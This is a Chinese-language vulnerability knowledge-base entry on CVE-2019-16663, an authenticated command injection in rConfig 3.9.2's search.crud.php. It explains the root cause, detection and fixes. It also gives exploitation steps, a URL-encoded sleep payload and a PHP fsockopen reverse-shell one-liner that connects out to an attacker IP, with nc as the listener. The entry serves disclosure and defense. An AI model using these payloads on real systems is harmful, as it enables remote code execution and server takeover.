---
id: web-php-rce-rconfig-search-crud-catcommand-command-injection
title: rConfig v3.9.2 登录后命令注入：search.crud.php 的 catCommand 拼入 find|xargs 管道，`""&&$(cmd)#` 执行（CVE-2019-16663）
type: scenario
domain: web
path: web/php/rce
technique: rconfig-catcommand-authenticated-command-injection
tags:
- rconfig
- php
- command-injection
- rce
- authenticated
- cve-2019-16663
cve:
- CVE-2019-16663
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: rConfig 3.9.2
verification:
  verified_by: V1247
  verified_at: '2026-12-14T11:51:19+08:00'
  notes: 已对照原文核对：search.crud.php 第25行入口条件、catCommand 拼入 find|xargs、""&&$(sleep 5)# 时间盲测 5066ms、登录后 PHP fsockopen 反弹 shell 均与源码截图、Burp 一致；修正引号包裹行号（27 filter_var、28 加引号）；未在真实环境复现完整登录+注入。
url: /docs/web/php/rce/web-php-rce-rconfig-search-crud-catcommand-command-injection/
draft: false
kb_aliases:
- CVE-2019-16663
- rConfig 授权 RCE
- catCommand 命令注入
- search.crud.php RCE
---

## 一句话结论

rConfig v3.9.2 登录用户在 `lib/crud/search.crud.php` 传入非空 `searchTerm` 即进入搜索分支，`catCommand` 被未过滤拼进 `find ... -name <catCommand> | xargs grep -il "<searchTerm>"` 并交给 `exec`；用 `""&&命令#` 闭合 `-name` 参数并用 `#` 注释掉管道后缀即可命令执行（CVE-2019-16663）。

## 原理

- 入口条件（第 25 行）：`isset($_GET['searchTerm']) && is_string(...) && !empty(...)` —— `searchTerm` 必须有任意非空值才会走到后面的 `exec`。
- 第 27 行 `$searchTerm = filter_var($_GET['searchTerm'], FILTER_SANITIZE_STRING);`，第 28 行再把 `searchTerm` 包进双引号；第 29 行 `$catCommand = $_GET['catCommand'];` 完全来自 GET，无过滤。
- 随后代码把 `catCommand` 拼进 `find /home/rconfig/data<subDir><nodeId> -name <catCommand> | xargs grep -il <searchTerm>`，第 63 行 `exec($command, ...)` 执行。
- 构造 `catCommand=""&&$(<cmd>)#`：拼接后为 `-name ""&&$(cmd)# | xargs grep -il "anything"`。`""` 使 `-name` 参数为空，`&&` 串联第二条命令；命令替换在 shell 展开阶段即执行（原文用 `` $(`sleep 5`) `` 形式做时间盲测），`#` 注释掉 `| xargs grep ...` 尾部，从而只执行注入命令。
- 因为 `searchTerm` 被双引号包裹，注入点选 `catCommand` 更直接；漏洞需要有效登录会话，命令以 Web 用户身份执行。

## 触发条件

- 攻击者持有 rConfig 有效账号或已窃取/破解的会话（弱口令、默认口令、凭据复用等）。
- 请求携带非空 `searchTerm`，且 `catCommand` 参数可控。
- PHP 未禁用 `exec`、`/bin/sh` 可用；目标可回连（拿 shell）或可用带外方式验证。

## 利用步骤

1. 登录：`POST /lib/crud/userprocess.php`，表单字段 `user`、`pass`、`sublogin=1`；随后 `GET /dashboard.php` 返回 200 表示登录成功（302 为凭据错误）。
2. 盲验证：`GET /lib/crud/search.crud.php?searchTerm=anything&catCommand=<urlencode('""&&$(`sleep 5`)#')>`，观察响应时间是否延迟约 5 秒。
3. 反弹 shell：`catCommand=""&&php -r '$sock=fsockopen("IP",PORT);exec("/bin/sh -i <&3 >&3 2>&3");'#`（URL 编码后发送），本地 `nc -lvp PORT` 接 shell。
4. 自动化：原文 Python 脚本用 `requests.Session` 登录后拼接 payload 发起请求。

## PoC

```text
# 时间盲测（约 5 秒延迟）
GET /lib/crud/search.crud.php?searchTerm=a&catCommand=%22%22%26%26%24%28%60sleep%205%60%29%23 HTTP/1.1
Host: target

# 响应示例（延迟约 5000ms）
{"category":null,"fileCount":"0","searchResult":"Empty"}
```

```text
# 反弹 shell（URL 编码后放入 catCommand）
""&&php -r '$sock=fsockopen("192.168.178.1",1337);exec("/bin/sh -i <&3 >&3 2>&3");'#
```

## 变体与关联

- 同版本未授权注入 CVE-2019-16662（`install/lib/ajaxHandlers/ajaxServerSettingsChk.php` 的 `rootUname`），见 [[web-php-rce-rconfig-ajaxserversettingschk-rootuname-command-injection]]。
- 变体：`sleep` 换成 DNS/HTTP 外带做盲打；`#` 不可用时尝试换行或其他注释组合；登录会话也可来自弱口令爆破或凭据复用。
- 修复提交为 rconfig/rconfig 的 6ea92aa（原文译者补充）。
- 边界：需要有效登录；账号被禁用或搜索接口被下线时不可用。

## 检测与防御

- 检测：`search.crud.php` 请求的 `catCommand` 含 `&&`、`$(`、反引号、`#` 等元字符；同一会话搜索接口响应时间异常或短时间频繁调用。
- 修复：升级到包含修复提交（6ea92aa）的版本；搜索功能改用参数化/白名单方式构造命令，避免字符串拼接进入 `exec`。
- 加固：强口令与 MFA 降低账号被用于该漏洞的概率；禁用 `exec` 或限制可执行命令；Web 服务最小权限运行；限制服务器出网。
